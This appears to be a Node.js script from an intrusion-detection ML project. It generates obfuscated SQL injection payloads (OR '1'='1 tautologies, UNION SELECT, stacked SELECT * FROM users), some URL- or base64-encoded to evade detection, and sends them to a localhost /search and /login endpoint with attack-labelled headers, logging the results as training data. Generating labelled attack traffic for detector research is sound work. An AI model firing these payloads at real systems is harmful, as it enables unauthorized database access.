const http = require("http");
const fs = require("fs");
const path = require("path");

const SERVER_HOST = "localhost";
const SERVER_PORT = 3000;
const LOG_DIR = "/Users/meenakshikumar/Desktop/machineLearning/ids_mlProject/logs";
const LOG_FILE = path.join(LOG_DIR, "attack_sql.json");

if (!fs.existsSync(LOG_DIR)) {
  fs.mkdirSync(LOG_DIR, { recursive: true });
}

function encodePayload(payload) {
  const techniques = [
    () => payload,
    () => encodeURIComponent(payload),
    () => payload.toUpperCase(),
    () => payload.split("").join(String.fromCharCode(8203)),
    () => Buffer.from(payload).toString("base64"),
    () => payload.replace(/a/gi, () => Math.random() > 0.5 ? "A" : "a"),
  ];
  return techniques[Math.floor(Math.random() * techniques.length)]();
}

function getSubtleSQLiPayloads() {
  const basePayloads = [
    { query: "search", variations: ["admin", "user", "test", "null", "or"] },
    { query: "id", variations: ["1", "2", "999", "0", "-1"] },
    { query: "category", variations: ["electronics", "books", "clothing", "toys"] },
    { query: "price", variations: ["100", "50", "200", "0"] },
    { query: "name", variations: ["john", "jane", "bob", "alice"] },
    { query: "email", variations: ["a@b.com", "test@test.org", "user@domain.net"] },
    { query: "status", variations: ["active", "pending", "deleted"] },
    { query: "role", variations: ["admin", "user", "guest"] },
    { query: "page", variations: ["1", "2", "3", "about", "contact"] },
    { query: "sort", variations: ["name", "date", "price", "relevance"] },
  ];
  
  const payloads = [];
  
  for (let i = 0; i < 30; i++) {
    const base = basePayloads[i % basePayloads.length];
    const variation = base.variations[i % base.variations.length];
    
    const obfTypes = [
      () => variation + "%27%20OR%20%271%27%3D%271",
      () => variation + "%22%20OR%20%221%22%3D%221",
      () => variation + "%20OR%20id%3D1--",
      () => variation + "%20OR%20%271%27%3D%272",
      () => variation + "?id=" + variation + "%20OR%201%3D1",
      () => variation + "?q=" + encodeURI(variation + "' OR '1'='1"),
      () => variation + "?search=" + Buffer.from(variation + "' OR 1=1").toString("base64"),
      () => variation + "?filter=" + variation.replace(/a/gi, "4").replace(/e/gi, "3"),
      () => variation + "?query=" + variation + "%20UNION%20SELECT%20NULL--",
      () => variation + "?name=" + variation + "%3B%20SELECT%20%2A%20FROM%20users--",
    ];
    
    const obfType = obfTypes[i % obfTypes.length];
    payloads.push({ field: base.query, value: obfType() });
  }
  
  return payloads;
}

function sendRequest(endpoint, payload, callback) {
  const data = JSON.stringify(payload);
  const options = {
    hostname: SERVER_HOST,
    port: SERVER_PORT,
    path: endpoint,
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Content-Length": Buffer.byteLength(data),
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
      "X-Request-Label": "attack",
      "X-Attack-Type": "sql_injection"
    }
  };

  const req = http.request(options, (res) => {
    let body = "";
    res.on("data", (chunk) => { body += chunk; });
    res.on("end", () => callback(null, res.statusCode, body));
  });

  req.on("error", (err) => callback(err));
  req.write(data);
  req.end();
}

function runSQLiAttacks(count = 30, minDelay = 50, maxDelay = 300) {
  const logs = [];
  const payloads = getSubtleSQLiPayloads();
  
  console.log(`Starting subtle SQL injection simulation (${count} requests)...`);
  
  payloads.slice(0, count).forEach((payloadData, i) => {
    const delay = Math.floor(Math.random() * (maxDelay - minDelay)) + minDelay;
    
    setTimeout(() => {
      const payload = {};
      payload[payloadData.field] = payloadData.value;
      
      const endpoint = Math.random() > 0.3 ? "/search" : "/login";
      
      sendRequest(endpoint, payload, (err, statusCode, body) => {
        logs.push({
          timestamp: new Date().toISOString(),
          type: "sql_injection",
          endpoint: endpoint,
          payload: payload,
          payload_length: JSON.stringify(payload).length,
          url_length: endpoint.length + payloadData.field.length + payloadData.value.length,
          status: statusCode || "error",
          error: err ? err.message : null
        });
        
        if (logs.length === count) {
          saveLogs(logs);
        }
      });
    }, i * delay);
  });
}

function saveLogs(logs) {
  fs.writeFileSync(LOG_FILE, JSON.stringify(logs, null, 2));
  console.log(`SQL injection simulation complete. ${logs.length} requests logged.`);
}

runSQLiAttacks(20, 100, 250);
